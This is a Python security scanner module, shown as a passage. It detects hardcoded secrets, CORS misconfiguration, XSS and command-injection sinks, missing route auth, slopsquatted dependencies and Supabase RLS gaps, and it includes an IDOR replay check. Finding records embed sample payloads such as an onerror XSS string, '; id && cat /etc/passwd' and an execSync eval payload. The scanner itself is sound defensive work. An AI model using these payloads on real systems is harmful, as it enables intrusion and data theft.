    """Pass 1 (Hardcoded Secrets) + CORS wildcard + JS XSS checks (never echoes secret values!)."""
    findings: list[CandidateFinding] = []
    lines = content.splitlines()
    for idx, line in enumerate(lines, start=1):
        # Hardcoded secret assignment (Python/JS/env-like code)
        m = _HARDCODED_SECRET_ASSIGN_RE.search(line)
        if m:
            var_name = m.group(1)
            val = m.group(3)
            if not val.startswith(("os.environ", "process.env", "REDACTED", "test-", "example")):
                # Redact value in snippet? Keep exact line for snapshot grounding ONLY if redacted,
                # wait: NEVER leak raw secrets into findings! Store variable declaration prefix only!
                safe_snip = f"{var_name} ="
                findings.append(
                    CandidateFinding(
                        rule_id="hardcoded_secret",
                        cwe="CWE-798",
                        title=f"Hardcoded secret literal assigned to {var_name}",
                        file=rel, line=idx, end_line=idx, evidence_snippet=safe_snip,
                        entry_point=f"{rel}:{idx} variable {var_name}",
                        payload_or_workflow="Extract hardcoded credential from source/bundle and replay against API",
                        impacted_target="credentials_and_api_access",
                        deterministic_fix=f'Move {var_name} to os.environ["{var_name}"] (or process.env) and rotate exposed key.',
                        cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="N"),
                    )
                )

        # Provider secret tokens anywhere in source
        red = rg.redact_pii_and_secrets(line)
        secret_hits = [h for h in red.findings if h not in {"ssn", "credit_card", "explicit_secret"}]
        if secret_hits and not m:
            # Ground strictly before the earliest secret match offset (NEVER slice into secret bytes!).
            match_starts = [
                sm.start()
                for _pat_name, pat in rg._SECRET_PATTERNS
                for sm in (pat.search(line),)
                if sm is not None
            ]
            earliest_start = min(match_starts) if match_starts else 0
            raw_prefix = line[:earliest_start].strip()
            safe_prefix = raw_prefix.split("=")[0].strip() if "=" in raw_prefix else raw_prefix
            if not safe_prefix or safe_prefix in {'"', "'", "(", "[", "{"}:
                safe_prefix = red.text.strip()
            findings.append(
                CandidateFinding(
                    rule_id="hardcoded_secret",
                    cwe="CWE-798",
                    title=f"Embedded provider credential ({','.join(secret_hits)})",
                    file=rel, line=idx, end_line=idx, evidence_snippet=safe_prefix or "[REDACTED:SECRET]",
                    entry_point=f"{rel}:{idx}",
                    payload_or_workflow="Harvest embedded token from source/client bundle",
                    impacted_target="external_provider_account",
                    deterministic_fix="Remove literal credential, read from server environment/vault, and rotate key immediately.",
                    cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="N"),
                )
            )

        # Permissive CORS wildcard with credentials (skip string literals / comments)
        stripped_line = line.strip()
        if (
            not stripped_line.startswith(("#", "//", "deterministic_fix=", "'", '"'))
            and re.search(r"(?:^|[\s(,])allow_origins\s*=\s*\[\s*['\"]\*['\"]\s*\]", line)
            and re.search(r"allow_credentials\s*[:=]\s*(?:True|true)\b", content)
        ):
            findings.append(
                CandidateFinding(
                    rule_id="cors_wildcard_credentials",
                    cwe="CWE-942",
                    title="CORS allows wildcard '*' origin alongside credentials",
                    file=rel, line=idx, end_line=idx, evidence_snippet=line.strip(),
                    entry_point=f"{rel}:{idx} CORS middleware",
                    payload_or_workflow="Cross-origin fetch with credentials: 'include' from attacker origin",
                    impacted_target="authenticated_api_responses",
                    deterministic_fix='Replace allow_origins=["*"] with an explicit trusted origin allowlist.',
                    cvss_metrics=dict(av="N", ac="L", pr="N", ui="R", scope="U", c="H", i="L", a="N"),
                )
            )

        # Exposed client-side service_role / privileged secret env var in frontend bundles
        m_pub = _CLIENT_EXPOSED_SERVICE_KEY_RE.search(line)
        if m_pub and not stripped_line.startswith(("#", "//", "'", '"')):
            var_pub = m_pub.group(1)
            findings.append(
                CandidateFinding(
                    rule_id="client_exposed_service_key",
                    cwe="CWE-798",
                    title=f"Privileged secret/service_role key exposed via public client prefix '{var_pub}'",
                    file=rel, line=idx, end_line=idx, evidence_snippet=var_pub,
                    entry_point=f"{rel}:{idx} client bundle env var",
                    payload_or_workflow="Browser bundle ships privileged service_role key bypassing all Supabase RLS policies",
                    impacted_target="full_database_and_auth",
                    deterministic_fix="Remove NEXT_PUBLIC_/VITE_/REACT_APP_ prefix, keep service_role keys server-only, and rotate immediately.",
                    cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="C", c="H", i="H", a="L"),
                    auto_patchable=False,
                )
            )

        # Client-side pricing / payment amount trust & unverified Stripe webhooks
        if Path(rel).suffix.lower() in _JS_EXTENSIONS:
            if _CLIENT_PRICE_TRUST_RE.search(line):
                findings.append(
                    CandidateFinding(
                        rule_id="client_side_pricing_trust",
                        cwe="CWE-840",
                        title="Payment/checkout amount trusted directly from client request body",
                        file=rel, line=idx, end_line=idx, evidence_snippet=line.strip(),
                        entry_point=f"{rel}:{idx} checkout/payment route",
                        payload_or_workflow="Attacker rewrites request body amount from $100 to $0.01 before payment gateway call",
                        impacted_target="billing_integrity",
                        deterministic_fix="Look up canonical product price server-side from catalog/DB; never trust client-supplied amount.",
                        cvss_metrics=dict(av="N", ac="L", pr="L", ui="N", scope="U", c="N", i="H", a="N"),
                        auto_patchable=False,
                    )
                )
            if _STRIPE_WEBHOOK_ROUTE_RE.search(line) and not re.search(
                r"\b(?:constructEvent|construct_event|verifyWebhookSignature|timingSafeEqual)\b", content
            ):
                findings.append(
                    CandidateFinding(
                        rule_id="unverified_payment_webhook",
                        cwe="CWE-345",
                        title="Stripe/payment webhook route lacks cryptographic signature verification",
                        file=rel, line=idx, end_line=idx, evidence_snippet=line.strip(),
                        entry_point=f"{rel}:{idx} payment webhook",
                        payload_or_workflow="Attacker forges checkout.session.completed event to grant paid access for free",
                        impacted_target="billing_and_entitlements",
                        deterministic_fix="Verify Stripe-Signature with stripe.webhooks.constructEvent(rawBody, sig, secret) before processing.",
                        cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="N", i="H", a="N"),
                        auto_patchable=False,
                    )
                )

        # JS/TS DOM XSS
        if Path(rel).suffix.lower() in _JS_EXTENSIONS and _JS_XSS_RE.search(line):
            findings.append(
                CandidateFinding(
                    rule_id="xss_unescaped_html",
                    cwe="CWE-79",
                    title="Direct HTML injection sink (innerHTML / dangerouslySetInnerHTML)",
                    file=rel, line=idx, end_line=idx, evidence_snippet=line.strip(),
                    entry_point=f"{rel}:{idx} DOM sink",
                    payload_or_workflow="<img src=x onerror=alert(document.domain)>",
                    impacted_target="browser_dom",
                    deterministic_fix="Use textContent or sanitize HTML via DOMPurify before rendering.",
                    cvss_metrics=dict(av="N", ac="L", pr="N", ui="R", scope="C", c="L", i="L", a="N"),
                    auto_patchable=False,
                )
            )
    return findings


def _scan_js_ts(rel: str, content: str) -> list[CandidateFinding]:
    """Structural JS/TS security checks: eval/exec, child_process.exec, secrets, CORS, and route auth."""
    findings: list[CandidateFinding] = []
    lines = content.splitlines()
    imports_child_exec = bool(
        re.search(r"""(?:import\s*\{[^}]*\bexec(?:Sync)?\b[^}]*\}\s*from\s*['"](?:node:)?child_process['"]|const\s*\{[^}]*\bexec(?:Sync)?\b[^}]*\}\s*=\s*require\(\s*['"](?:node:)?child_process['"]\s*\))""", content)
    )
    has_js_credentials = bool(
        re.search(r"\bcredentials\s*:\s*true\b|Access-Control-Allow-Credentials['\"\s,:]+(?:true|['\"]true['\"])", content, re.I)
    )
    is_next_route = bool(re.search(r"(?:^|/)app/.+/route\.(?:[cm]?[jt]sx?)$", rel))
    in_block_comment = False

    for idx, raw_line in enumerate(lines, start=1):
        code_line = raw_line
        if in_block_comment:
            end_pos = code_line.find("*/")
            if end_pos == -1:
                continue
            in_block_comment = False
            code_line = code_line[end_pos + 2 :]
        code_line = re.sub(r"/\*.*?\*/", " ", code_line)
        start_pos = code_line.find("/*")
        if start_pos != -1:
            in_block_comment = True
            code_line = code_line[:start_pos]
        line = code_line
        stripped = line.strip()
        if not stripped or stripped.startswith("//"):
            continue
        raw_stripped = raw_line.strip()
        if raw_stripped.startswith("/*") and "*/" in raw_stripped:
            ev_snip = raw_stripped[raw_stripped.rfind("*/") + 2 :].strip() or stripped
        else:
            ev_snip = raw_stripped

        # 1. JS/TS unsafe eval / new Function / string-arg timers
        if _JS_EVAL_RE.search(line):
            findings.append(
                CandidateFinding(
                    rule_id="unsafe_eval_exec",
                    cwe="CWE-95",
                    title="Arbitrary JS execution via eval() / new Function()",
                    file=rel, line=idx, end_line=idx, evidence_snippet=ev_snip,
                    entry_point=f"{rel}:{idx} dynamic code evaluation",
                    payload_or_workflow="process.mainModule.require('child_process').execSync('id')",
                    impacted_target="js_runtime",
                    deterministic_fix="Replace eval()/new Function() with JSON.parse() or an explicit safe parser.",
                    cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="H"),
                    auto_patchable=False,
                )
            )

        # 2. JS/TS child_process.exec / execSync shell command injection
        if _JS_CHILD_EXEC_RE.search(line) or (imports_child_exec and _JS_IMPORTED_EXEC_RE.search(line)):
            findings.append(
                CandidateFinding(
                    rule_id="cmd_injection_shell",
                    cwe="CWE-78",
                    title="Shell command execution via child_process.exec()",
                    file=rel, line=idx, end_line=idx, evidence_snippet=ev_snip,
                    entry_point=f"{rel}:{idx} shell command argument",
                    payload_or_workflow="; id && cat /etc/passwd",
                    impacted_target="host_shell",
                    deterministic_fix="Use child_process.execFile() / spawn(..., { shell: false }) with explicit argv array.",
                    cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="H"),
                    auto_patchable=False,
                )
            )

        # 3. JS/TS object-property hardcoded secret (camelCase / colon syntax)
        m_sec = _JS_SECRET_PROP_RE.search(line)
        if m_sec:
            var_name, val = m_sec.group(1), m_sec.group(3)
            if not val.startswith(("process.env", "REDACTED", "test-", "example")):
                findings.append(
                    CandidateFinding(
                        rule_id="hardcoded_secret",
                        cwe="CWE-798",
                        title=f"Hardcoded secret literal assigned to {var_name}",
                        file=rel, line=idx, end_line=idx, evidence_snippet=f"{var_name}:",
                        entry_point=f"{rel}:{idx} property {var_name}",
                        payload_or_workflow="Extract hardcoded credential from JS/TS source or client bundle",
                        impacted_target="credentials_and_api_access",
                        deterministic_fix=f"Move {var_name} to process.env.{var_name} and rotate exposed key.",
                        cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="N"),
                    )
                )

        # 4. JS/TS CORS wildcard with credentials
        if has_js_credentials and (
            re.search(r"""\borigin\s*:\s*(?:['"]\*['"]|true\b)""", line)
            or re.search(r"""Access-Control-Allow-Origin['"\s,:]+['"]\*['"]""", line, re.I)
        ):
            findings.append(
                CandidateFinding(
                    rule_id="cors_wildcard_credentials",
                    cwe="CWE-942",
                    title="CORS allows wildcard/reflected origin alongside credentials",
                    file=rel, line=idx, end_line=idx, evidence_snippet=ev_snip,
                    entry_point=f"{rel}:{idx} CORS configuration",
                    payload_or_workflow="Cross-origin fetch with credentials: 'include' from attacker origin",
                    impacted_target="authenticated_api_responses",
                    deterministic_fix='Replace wildcard origin with an explicit trusted origin allowlist.',
                    cvss_metrics=dict(av="N", ac="L", pr="N", ui="R", scope="U", c="H", i="L", a="N"),
                )
            )

        # 5. Next.js App Router / Express unauthenticated route handlers (advisory only)
        if is_next_route:
            m_next = sf._NEXT_EXPORT_RE.search(line)
            if m_next:
                route_path = "/" + re.sub(r"^(?:.*/)?app/", "", rel)
                route_path = sf.normalize_route_path(re.sub(r"/route\.[^/]+$", "", route_path) or "/")
                if route_path.lower() not in _PUBLIC_ROUTE_PATHS:
                    window = "\n".join(lines[max(0, idx - 2) : min(len(lines), idx + 20)])
                    if not (sf._AUTH_HINT_RE.search(window) or _JS_AUTH_CHECK_RE.search(window)):
                        findings.append(
                            CandidateFinding(
                                rule_id="missing_route_auth",
                                cwe="CWE-306",
                                title=f"Next.js route handler {m_next.group(1)} ({route_path}) lacks authentication check",
                                file=rel, line=idx, end_line=idx, evidence_snippet=ev_snip,
                                entry_point=f"{rel}:{idx} {m_next.group(1)} {route_path}",
                                payload_or_workflow=f"Send unauthenticated {m_next.group(1)} request to {route_path}",
                                impacted_target="route_access_control",
                                deterministic_fix="Verify session/JWT (getServerSession/requireAuth) at the top of the route handler.",
                                cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="L", a="N"),
                                auto_patchable=False,
                            )
                        )
        else:
            m_js_route = sf._JS_ROUTE_RE.search(line)
            if m_js_route:
                norm_path = sf.normalize_route_path(m_js_route.group(2))
                if norm_path.lower() not in _PUBLIC_ROUTE_PATHS:
                    window = "\n".join(lines[max(0, idx - 2) : min(len(lines), idx + 16)])
                    if not (sf._AUTH_HINT_RE.search(window) or _JS_AUTH_CHECK_RE.search(window)):
                        findings.append(
                            CandidateFinding(
                                rule_id="missing_route_auth",
                                cwe="CWE-306",
                                title=f"JS route handler {m_js_route.group(1).upper()} {norm_path} lacks authentication middleware",
                                file=rel, line=idx, end_line=idx, evidence_snippet=ev_snip,
                                entry_point=f"{rel}:{idx} {m_js_route.group(1).upper()} {norm_path}",
                                payload_or_workflow=f"Send unauthenticated request to {norm_path}",
                                impacted_target="route_access_control",
                                deterministic_fix="Add authentication middleware before the route handler.",
                                cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="L", a="N"),
                                auto_patchable=False,
                            )
                        )
    return findings


def _scan_dependencies_slopsquatting(
    snapshot: sf.RepoSnapshot,
    known_valid_packages: frozenset[str] = frozenset(),
) -> list[CandidateFinding]:
    """Pass 4A: Detect hallucinated/slopsquatted packages, typosquats, and unpinned deps."""
    findings: list[CandidateFinding] = []
    valid_pypi = _POPULAR_PYPI | known_valid_packages
    valid_npm = _POPULAR_NPM | known_valid_packages

    for rel, content in sorted(snapshot.files.items()):
        name = Path(rel).name
        if name == "requirements.txt":
            for idx, raw in enumerate(content.splitlines(), start=1):
                line = raw.split("#", 1)[0].strip()
                if not line or line.startswith("-"):
                    continue
                pkg = re.split(r"[=<>!~;\[\s]", line, maxsplit=1)[0].strip().lower()
                if not pkg:
                    continue
                is_hallucinated = any(p.match(pkg) for p in _HALLUCINATED_PKG_PATTERNS)
                typosquat_of = None
                if pkg not in valid_pypi:
                    for popular in sorted(_POPULAR_PYPI):
                        if len(popular) >= 5 and _levenshtein(pkg, popular) == 1:
                            typosquat_of = popular
                            break
                if is_hallucinated or typosquat_of:
                    why = f"typosquat of '{typosquat_of}'" if typosquat_of else "matches AI-hallucinated package pattern"
                    findings.append(
                        CandidateFinding(
                            rule_id="slopsquat_dependency",
                            cwe="CWE-829",
                            title=f"Suspicious/slopsquatted PyPI dependency '{pkg}' ({why})",
                            file=rel, line=idx, end_line=idx, evidence_snippet=raw.strip(),
                            entry_point=f"{rel}:{idx} pip install",
                            payload_or_workflow=f"Attacker registers hallucinated/typosquatted package '{pkg}' on PyPI for install-time RCE",
                            impacted_target="build_and_runtime_supply_chain",
                            deterministic_fix=f"Verify package '{pkg}' on PyPI, replace with authentic package"
                            + (f" '{typosquat_of}'" if typosquat_of else "") + " pinned with exact hash.",
                            cvss_metrics=dict(av="N", ac="L", pr="N", ui="R", scope="C", c="H", i="H", a="H"),
                            auto_patchable=False,
                        )
                    )
        elif name == "package.json":
            try:
                data = json.loads(content)
            except ValueError:
                continue
            deps = {}
            for section in ("dependencies", "devDependencies"):
                if isinstance(data.get(section), dict):
                    deps.update(data[section])
            for pkg_raw in sorted(deps):
                pkg = str(pkg_raw).lower()
                is_hallucinated = any(p.match(pkg) for p in _HALLUCINATED_PKG_PATTERNS)
                typosquat_of = None
                if pkg not in valid_npm:
                    for popular in sorted(_POPULAR_NPM):
                        if len(popular) >= 5 and _levenshtein(pkg, popular) == 1:
                            typosquat_of = popular
                            break
                if is_hallucinated or typosquat_of:
                    line_no = 1
                    for i, ln in enumerate(content.splitlines(), start=1):
                        if f'"{pkg_raw}"' in ln:
                            line_no = i
                            break
                    why = f"typosquat of '{typosquat_of}'" if typosquat_of else "matches AI-hallucinated npm package pattern"
                    findings.append(
                        CandidateFinding(
                            rule_id="slopsquat_dependency",
                            cwe="CWE-829",
                            title=f"Suspicious/slopsquatted npm dependency '{pkg_raw}' ({why})",
                            file=rel, line=line_no, end_line=line_no, evidence_snippet=f'"{pkg_raw}"',
                            entry_point=f"{rel}:{line_no} npm install",
                            payload_or_workflow=f"Attacker claims '{pkg_raw}' on npm with malicious postinstall script",
                            impacted_target="build_and_runtime_supply_chain",
                            deterministic_fix=f"Remove '{pkg_raw}' or replace with verified package in lockfile.",
                            cvss_metrics=dict(av="N", ac="L", pr="N", ui="R", scope="C", c="H", i="H", a="H"),
                            auto_patchable=False,
                        )
                    )
    return findings


def _scan_sql_rls(rel: str, content: str) -> list[CandidateFinding]:
    """Pass 4B: Audit SQL/Supabase schemas for missing RLS, USING(true) policies, and anon grants."""
    findings: list[CandidateFinding] = []
    lines = content.splitlines()
    rls_enabled = {m.group(1).lower() for m in _ENABLE_RLS_RE.finditer(content)}

    for m in _CREATE_TABLE_RE.finditer(content):
        table = m.group(1)
        if table.lower() not in rls_enabled:
            line_no = content[: m.start()].count("\n") + 1
            findings.append(
                CandidateFinding(
                    rule_id="missing_db_rls",
                    cwe="CWE-284",
                    title=f"Table '{table}' created without ENABLE ROW LEVEL SECURITY",
                    file=rel, line=line_no, end_line=line_no,
                    evidence_snippet=lines[line_no - 1].strip(),
                    entry_point=f"{rel}:{line_no} table {table}",
                    payload_or_workflow=f"Client queries PostgREST/Supabase table '{table}' directly without row isolation",
                    impacted_target=f"database_table:{table}",
                    deterministic_fix=f"Add ALTER TABLE {table} ENABLE ROW LEVEL SECURITY; and an owner/tenant policy.",
                    cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="N"),
                )
            )

    for m in _OPEN_POLICY_RE.finditer(content):
        line_no = content[: m.start()].count("\n") + 1
        end_line = content[: m.end()].count("\n") + 1
        findings.append(
            CandidateFinding(
                rule_id="open_rls_policy_true",
                cwe="CWE-863",
                title="Permissive RLS policy uses USING (true) / WITH CHECK (true)",
                file=rel, line=line_no, end_line=end_line,
                evidence_snippet="\n".join(lines[line_no - 1 : end_line]).strip(),
                entry_point=f"{rel}:{line_no} RLS policy",
                payload_or_workflow="Any authenticated or anon user reads/mutates every tenant's rows",
                impacted_target="multi_tenant_database",
                deterministic_fix="Replace USING (true) with USING (auth.uid() = owner_id).",
                cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="N"),
            )
        )

    for m in _SUPERFICIAL_AUTH_RLS_RE.finditer(content):
        line_no = content[: m.start()].count("\n") + 1
        end_line = content[: m.end()].count("\n") + 1
        findings.append(
            CandidateFinding(
                rule_id="superficial_rls_authenticated_only",
                cwe="CWE-863",
                title="Superficial RLS policy allows ANY authenticated user to access every tenant's rows",
                file=rel, line=line_no, end_line=end_line,
                evidence_snippet="\n".join(lines[line_no - 1 : end_line]).strip(),
                entry_point=f"{rel}:{line_no} superficial RLS policy",
                payload_or_workflow="Any logged-in user dumps all other users' rows because policy checks auth.role()='authenticated' without auth.uid() = owner_id",
                impacted_target="multi_tenant_database",
                deterministic_fix="Replace auth.role() = 'authenticated' / auth.uid() IS NOT NULL with auth.uid() = owner_id.",
                cvss_metrics=dict(av="N", ac="L", pr="L", ui="N", scope="U", c="H", i="H", a="N"),
            )
        )

    for m in _ANON_GRANT_RE.finditer(content):
        line_no = content[: m.start()].count("\n") + 1
        findings.append(
            CandidateFinding(
                rule_id="overbroad_anon_grant",
                cwe="CWE-732",
                title="Direct table grant to anon/public role",
                file=rel, line=line_no, end_line=line_no,
                evidence_snippet=lines[line_no - 1].strip(),
                entry_point=f"{rel}:{line_no} SQL GRANT",
                payload_or_workflow="Unauthenticated anon role invokes table operation directly",
                impacted_target="database_privileges",
                deterministic_fix="Revoke direct grants from anon/public and require authenticated RLS-scoped roles.",
                cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="L", a="N"),
                auto_patchable=False,
            )
        )
    return findings


def _run_council(snapshot: sf.RepoSnapshot, cand: CandidateFinding) -> VerifiedFinding:
    """3-Way Adversarial Verification Council (Advocate + Skeptic + Judge) with mechanical unanimity."""
    grounded, line, end_line = verify_evidence_in_snapshot(
        snapshot, cand.file, cand.line, cand.end_line, cand.evidence_snippet
    )
    score, severity = ev.compute_cvss31(**cand.cvss_metrics)

    # 1. Advocate builds strongest grounded case.
    if not grounded:
        adv = CouncilVote("advocate", "uncertain", severity, "Evidence snippet not uniquely grounded in snapshot", False)
    else:
        adv = CouncilVote(
            "advocate", "validated", severity,
            f"Grounded {cand.cwe} at {cand.file}:{line}; attack path {cand.payload_or_workflow}",
            True,
        )

    # 2. Skeptic actively tries to disprove (test file, existing guard, dead/commented code).
    is_test_file = bool(re.search(r"(?:^|/)tests?/|test_[^/]+\.py$|\.test\.[jt]sx?$", cand.file))
    stripped_snip = cand.evidence_snippet.strip()
    is_comment = stripped_snip.startswith(("#", "//", "--", "/*"))
    if not grounded:
        skep = CouncilVote("skeptic", "rejected", "info", "Unverified citation cannot be confirmed", False)
    elif is_comment:
        skep = CouncilVote("skeptic", "rejected", "info", "Match is inside a comment, not executable code", True)
    elif is_test_file and cand.rule_id not in {"hardcoded_secret", "slopsquat_dependency"}:
        skep = CouncilVote("skeptic", "uncertain", "low", "Located inside test fixture rather than production route", True)
    else:
        skep = CouncilVote(
            "skeptic", "validated", severity,
            f"No deterministic guard neutralizes {cand.rule_id} in {cand.file}:{line}",
            True,
        )

    # 3. Judge enforces HARD MECHANICAL UNANIMITY (both Advocate & Skeptic validated, same severity, read_evidence=True).
    unanimous = (
        adv.read_evidence
        and skep.read_evidence
        and adv.verdict == "validated"
        and skep.verdict == "validated"
        and adv.severity == skep.severity
        and severity != "low"
    )
    if skep.verdict == "rejected":
        final_status = "rejected"
        judge_rationale = f"Rejected by Skeptic: {skep.rationale}"
    elif unanimous:
        final_status = "validated"
        judge_rationale = f"Unanimous council validation ({severity}, CVSS {score}) on grounded evidence"
    else:
        final_status = "uncertain"
        judge_rationale = f"Downgraded to uncertain: advocate={adv.verdict}/{adv.severity}, skeptic={skep.verdict}/{skep.severity}"

    judge = CouncilVote("judge", final_status, severity, judge_rationale, adv.read_evidence and skep.read_evidence)

    # Ensure ZERO raw secrets in stored snippet!
    safe_snippet = rg.redact_pii_and_secrets(cand.evidence_snippet).text
    fid = "fnd_" + hashlib.sha256(
        f"{cand.file}|{cand.rule_id}|{cand.cwe}|{line}|{safe_snippet}".encode("utf-8")
    ).hexdigest()[:16]
    ev_rec = ev.make_evidence(
        subject_sha256=snapshot.source_hash,
        tool="karak.scanner",
        operation=cand.rule_id,
        parameters={"file": cand.file, "line": line, "end_line": end_line},
        normalized_result={"cwe": cand.cwe, "status": final_status, "cvss": score},
        confidence=ev.Confidence.OBSERVED if grounded else ev.Confidence.INFERRED,
        authority=ev.Authority.SHIPPED_ARTIFACT,
        coverage="partial" if snapshot.omitted_files > 0 else "complete",
        display_path=cand.file,
    )
    counter = cand.counterevidence_hint or (
        f"Skeptic checked comments/test-scope/local guards at {cand.file}:{line}: {skep.rationale}"
    )
    return VerifiedFinding(
        finding_id=fid,
        rule_id=cand.rule_id,
        cwe=cand.cwe,
        title=cand.title,
        status=final_status,
        severity=severity,
        cvss_score=score,
        file=cand.file,
        line=line,
        end_line=end_line,
        evidence_snippet=safe_snippet,
        evidence_id=ev_rec.evidence_id,
        entry_point=cand.entry_point,
        payload_or_workflow=cand.payload_or_workflow,
        impacted_target=cand.impacted_target,
        deterministic_fix=cand.deterministic_fix,
        counterevidence=counter,
        votes=(adv, skep, judge),
        auto_patchable=cand.auto_patchable,
    )


def scan_workspace(
    root: Path | str,
    *,
    known_valid_packages: frozenset[str] = frozenset(),
) -> ScanReport:
    """Execute all 4 pre-production security passes over a TOCTOU-hardened RepoSnapshot."""
    snapshot = sf.create_snapshot(root)
    routes = sf.extract_routes(snapshot)
    candidates: list[CandidateFinding] = []

    for rel, content in sorted(snapshot.files.items()):
        ext = Path(rel).suffix.lower()
        candidates.extend(_scan_secrets_and_cors(rel, content))
        if ext == ".py":
            candidates.extend(_scan_python_ast(rel, content))
        elif ext in _JS_EXTENSIONS:
            candidates.extend(_scan_js_ts(rel, content))
        elif ext == ".sql":
            candidates.extend(_scan_sql_rls(rel, content))

    candidates.extend(_scan_dependencies_slopsquatting(snapshot, known_valid_packages))
    candidates.extend(agentic_supply_chain.scan_agentic_supply_chain(snapshot))

    validated: list[VerifiedFinding] = []
    uncertain: list[VerifiedFinding] = []
    rejected: list[VerifiedFinding] = []
    seen_ids: set[str] = set()

    for cand in candidates:
        vf = _run_council(snapshot, cand)
        if vf.finding_id in seen_ids:
            continue
        seen_ids.add(vf.finding_id)
        if vf.status == "validated":
            validated.append(vf)
        elif vf.status == "uncertain":
            uncertain.append(vf)
        else:
            rejected.append(vf)

    return ScanReport(
        source_hash=snapshot.source_hash,
        findings=tuple(validated),
        uncertain=tuple(uncertain),
        rejected=tuple(rejected),
        routes_count=len(routes),
        omitted_files=snapshot.omitted_files,
    )


@dataclass(frozen=True)
class IDORReplayResult:
    route: str
    resource_id: str
    owner_status: int
    attacker_status: int
    anon_status: int
    vulnerable: bool
    leaked_canary: bool
    reason: str


def run_two_account_idor_replay(
    handler: Callable[[str | None, str | None, str, str], tuple[int, str]],
    *,
    route: str,
    resource_id: str,
    owner_id: str,
    owner_tenant: str,
    attacker_id: str,
    attacker_tenant: str,
    owner_canary: str,
) -> IDORReplayResult:
    """Pass 2 dynamic check: verify Account A succeeds while Account B & Anonymous are blocked
    with 0 leaked canary bytes!
    """
    owner_status, owner_body = handler(owner_id, owner_tenant, route, resource_id)
    if not 200 <= owner_status < 300 or owner_canary not in owner_body:
        return IDORReplayResult(
            route, resource_id, owner_status, 0, 0, False, False, "positive_control_failed"
        )
    atk_status, atk_body = handler(attacker_id, attacker_tenant, route, resource_id)
    anon_status, anon_body = handler(None, None, route, resource_id)

    leaked = owner_canary in atk_body or owner_canary in anon_body
    atk_allowed = 200 <= atk_status < 300
    anon_allowed = 200 <= anon_status < 300
    vulnerable = leaked or atk_allowed or anon_allowed
    reason = "idor_confirmed" if vulnerable else "isolated_clean"
    return IDORReplayResult(
        route=route,
        resource_id=resource_id,
        owner_status=owner_status,
        attacker_status=atk_status,
        anon_status=anon_status,
        vulnerable=vulnerable,
        leaked_canary=leaked,
        reason=reason,
    )
